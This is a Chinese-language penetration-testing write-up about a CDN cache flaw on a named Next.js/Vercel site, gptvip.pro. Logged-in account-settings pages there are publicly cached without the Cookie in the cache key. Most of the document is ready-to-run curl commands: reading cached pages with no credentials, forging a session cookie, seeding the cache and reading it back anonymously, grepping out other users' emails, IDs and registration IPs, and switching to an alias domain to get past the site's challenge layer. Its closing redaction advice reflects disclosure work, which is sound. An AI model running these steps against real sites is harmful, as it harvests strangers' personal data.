# CDN 边缘缓存键不含 Cookie：账号设置页 HTML 被公共缓存复用（可读他人完整 better-auth user 对象）

## 一句话原理
Next.js App Router 部署在带边缘缓存的托管平台上（本例 Vercel；主域 `gptvip.pro` 的别名域 `static.gptvip.pro` 指向同一 deployment）。源站对「需要登录的账号设置页」同时下发两套互相矛盾的缓存策略：

```
cache-control: private, no-cache, no-store, max-age=0, must-revalidate   # 源站语义，被边缘忽略
cdn-cache-control: public, s-maxage=3600, stale-while-revalidate=14400   # 边缘实际执行
vary: rsc, next-router-state-tree, next-router-prefetch, next-router-segment-prefetch  # 不含 Cookie
```

边缘按 `cdn-cache-control` 执行，**缓存键 = URL(+query)**。于是「按某个用户身份渲染好的 HTML」被公共缓存 1 小时（可 stale 复用 4 小时）：任何零凭据请求，只要 URL 相同就拿到同一份字节，包括内联在 HTML / RSC flight 里的用户对象。

## 前置条件
1. 目标有「登录后才个性化」的页面（账号设置 / 订单 / 钱包 / 推广等），且主域存在同 deployment 的静态别名域（常见 `static.<主域>`、`<project>.<平台默认域>`）。
2. **零凭据即可判定**；若要主动写缓存，需一个有效会话 Cookie（本例 Better-Auth：`__Secure-better-auth.session_token`，Domain=.主域、Secure/HttpOnly/SameSite=lax）。
3. **必须直连**：`curl --noproxy '*'`。这类目标经 mitm 代理常 TLS 不通或响应被改写 → 全阴性假结论。
4. 固定同一 UA（UA 一般不进缓存键，但字节级对照需要一致）。

## 步骤 1：零凭据判定是否已被公共缓存
```bash
H=static.<主域>            # 同 deployment 的别名域；主域常被边缘质询层 403，改用别名域
P=/Settings/profile        # 换目标：任一登录后个性化页
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" -D h_anon.txt -o anon.html \
     -w 'HTTP=%{http_code} SIZE=%{size_download}\n' "https://$H$P"
```
判据（同时成立才算命中）：
- 边缘缓存状态头 `HIT`（Vercel 系 `x-vercel-cache: HIT`；Cloudflare 系 `cf-cache-status: HIT`）
- `age: <N>`，N>0
- 同响应里 `cache-control: private...` 与 `cdn-cache-control: public...` 并存
- `vary` 列表中**没有 Cookie**
- 本例实测指纹：`/Settings/profile` → 200 / 374776B / HIT / age=3245；`/Settings/security` → 200 / 374202B / HIT / age=3592

> 关键认知：**不需要任何凭据**。缓存里躺着的是别人回源时渲染好的产物。

## 步骤 2：强制 MISS 对照，证明服务端确实按身份渲染
同一路径加随机 query 让缓存键变化，让带会话与匿名各打一个**不同**的随机值：
```bash
CB=$RANDOM$RANDOM
# 带会话（有会话则填；没有可跳过本对照，仅用步骤 3a 也成立）
curl -sS -k --noproxy '*' -A "$UA" -b "$COOKIE" -D h_sess.txt -o sess_cb.html \
     "https://$H$P?cb=$CB"
# 匿名，注意必须换一个随机值
curl -sS -k --noproxy '*' -A "$UA" -D h_anoncb.txt -o anon_cb.html \
     "https://$H$P?cb=${CB}9"
md5sum sess_cb.html anon_cb.html
```
判据：
- 两片都必须 `MISS` / `age: 0`（若仍 HIT，换更长随机串或加毫秒时间戳）
- **体积与 md5 必须不同** → 证明服务端按登录态渲染出差异化 HTML
- 本例：带会话 375064B vs 匿名 365242B；匿名强制回源片里 `email` 只有 `support@your-domain.com`、UUID 命中 0 条 → 该页本身不展示任何用户数据，**排除「页面本来就展示公共内容」的误判**

## 步骤 3：跨身份实证（这一步才把 medium 升级为 high）
### 3a 纯匿名读
不带任何 Cookie 直接 GET 规范化 URL，拿 `HIT` 片，grep 身份标记：
```bash
curl -sS -k --noproxy '*' -A "$UA" -D h_a.txt -o a.html "https://$H$P"
grep -oE '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}' a.html | sort -u
grep -oE '[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}' a.html | sort -u
```

### 3b 完全伪造 cookie（最硬的跨身份证据）
用签名非法、指向不存在用户的 Cookie —— **证明返回的不是"我自己的数据"**：
```bash
curl -sS -k --noproxy '*' -A "$UA" \
  -b '__Secure-better-auth.session_token=FAKEUSER999.INVALIDSIGNATURE%3D' \
  -D h_fake.txt -o fake.html "https://$H$P"
```
判据：仍 `200 + HIT + age>0`，且 `md5(fake.html) == md5(a.html)` 逐字节相同。

### 3c 主动写缓存 → 匿名读（闭环，可选但最有说服力）
```bash
# STEP A 带会话写：随机 cb 保证 MISS，服务端按该身份渲染并写入边缘
curl -sS -k --noproxy '*' -A "$UA" -b "$COOKIE" -D hA.txt -o bA.html \
     "https://$H$P?cb=uniq$RANDOM"
# STEP B 等 2~5 秒，完全匿名读同一 URL（不带 Cookie）
curl -sS -k --noproxy '*' -A "$UA" -D hB.txt -o bB.html \
     "https://$H$P?cb=uniq<同一个值>"
md5sum bA.html bB.html
```
判据：STEP B 为 `HIT`（本例 age=3）、体积/md5 与 STEP A 完全相同，且匿名片里含该用户身份字段。本例即 375064B / md5 c63bcfd8… 双片一致。

### 本例读到的字段（better-auth user 对象，内联在 HTML 与 RSC flight 中）
```json
{"name":"...","email":"<受害者邮箱>","emailVerified":true,
 "image":"https://pub-<hash>.r2.dev/uploads/...svg",
 "createdAt":"...","updatedAt":"...","utmSource":"","ip":"<注册IP>",
 "locale":"zh","disabled":false,"id":"<userId UUID>"}
```
另有表单预填：`<input ... disabled value="<受害者邮箱>"/>`。
危害面：跨用户 PII（邮箱 + 邮箱验证态 + 注册 IP + userId + 实名/昵称 + 头像地址），可用于定向钓鱼、账号关联与用户画像；且 `s-maxage=3600 / stale-while-revalidate=14400` 意味着一次回源即被全站复用数小时。

## 步骤 4：RSC flight 通道同样泄露
Next.js 客户端走 RSC 取数时是同一套缓存键，正文变成 `text/x-component`：
```bash
# 带会话写
curl -sS -k --noproxy '*' -A "$UA" -b "$COOKIE" -H 'RSC: 1' \
     -D h_rscA.txt -o rscA.html "https://$H$P?_rsc=rsc$RANDOM"
# 匿名读同一 URL
curl -sS -k --noproxy '*' -A "$UA" -H 'RSC: 1' \
     -D h_rscB.txt -o rscB.html "https://$H$P?_rsc=rsc<同一个值>"
```
本例：带会话 MISS 211558B / md5 40ab3363…；匿名 3 秒后 HIT / age=3 / 同 md5，正文含邮箱与 userId。**别只测 HTML，RSC 通道也要取片。**

## 页面对照矩阵（同一 layout 逐个单测，不要用"同 layout"推定）
本例实测（零凭据或伪造 cookie）：
| URL | 码 | 体积 | 边缘状态 | age | 结论 |
|---|---|---|---|---|---|
| /Settings/profile | 200 | 374776 | HIT | 3245 | **泄露**，含完整 user 对象 |
| /Settings/security | 200 | 374202 | HIT | 3592 | **泄露**，同字段 |
| /Settings/payments | 200 | 384459 | HIT/STALE | 5947 | 缓存成立，需检查是否内联订单/余额 |
| /en/Settings/payments | 200 | 365618 | MISS | 0 | 该路径未入缓存 |
| /Settings/agent-earnings | 307 | 235900 | MISS | 0 | 跳转不被缓存 |
| /Settings/agent-referrals | 307 | 236395 | MISS | 0 | 跳转不被缓存 |
| /Admin、/Admin/users、/Admin/payments、/Admin/card-keys、/Admin/card-keys/used、/en/Admin/users | 307 | ~104K | **MISS（连打 3 次仍 MISS）** | 0 | 不构成泄露 |

## 已证否 / 不成立的路线（别再走）
1. **/Admin/\* 缓存泄露**：匿名全 307 → `/sign-in`，普通会话（isAdmin=false）全 307 → `/no-permission`；虽然响应也带 `cdn-cache-control: public`，但 **307 不被边缘缓存**，`x-vercel-cache` 恒 MISS、age 恒 0，真管理员视图从未进入公共缓存键。此路不通。
2. **`_rsc` 缓存键碰撞（CVE-2026-44576 / 44582 形态）**：对 `/Settings/payments?_rsc=<5 种相对路径变体：../../Settings/profile、%2e%2e%2f…、x/../profile、.%2Fprofile、profile>` 全部 MISS，体积恒 208181B，未命中另一 URL 的缓存条目；`_rsc` 值被当作独立缓存键（不同随机值体积 208648 vs 208181 不同）。本部署不成立。
3. 只证明"策略配置混乱"而没有身份差量 → 不能宣称跨用户泄露，最多 low/medium。

## 失败时的常见原因（按频率）
| 现象 | 原因 | 处置 |
|---|---|---|
| curl (35)/(60) code=000、TLS EOF | 走了本机/平台 mitm 代理 | 一律 `--noproxy '*'`；Python 用 `requests(trust_env=False)` / `ProxyHandler({})` |
| 200 但永远 MISS、age=0 | 落到不同 POP，或该 URL 不在缓存规则内 | 同 URL 连打 2~3 次（间隔几秒）看是否转 HIT；确认响应含 `cdn-cache-control` |
| 302/307 跳登录 | Cookie 无效/前缀写错（`__Secure-` 必须 HTTPS+Secure），或该页本就要鉴权 | 用真登录后的 cookie；307 本身说明该路径不入缓存，换页面 |
| 两次对照体积完全相同 | 第二次命中了第一份缓存 | 两侧都必须用**不同**随机 `?cb=` 强制 MISS 后再比 |
| `vary` 含 Cookie | 缓存键已区分身份，本类缺陷不成立 | 放弃该结论，改查路径归一化 / Host / X-Forwarded-Host |
| `cdn-cache-control` 与 `cache-control: private` 并存就以为"不会缓存" | 这正是典型形态 | 以 `HIT` + `age` 为准，边缘优先 `cdn-cache-control` |
| 主域 403 + 质询头 | 边缘质询层按域名生效 | 换同 deployment 别名域 |

## 取证要点
- 落盘四件套：响应头原文（`-D`）、HIT 片 body、强制 MISS 的带会话/匿名两片、伪造 cookie 片；记录 size 与 md5。
- 结论措辞区分「机制成立」（medium）与「实证跨用户数据」（按字段定 high/critical），本条已到后者。
- 报告里对 PII 做脱敏（邮箱局部打码、IP 打码），只保留字段结构 + md5/体积作为可复核指纹。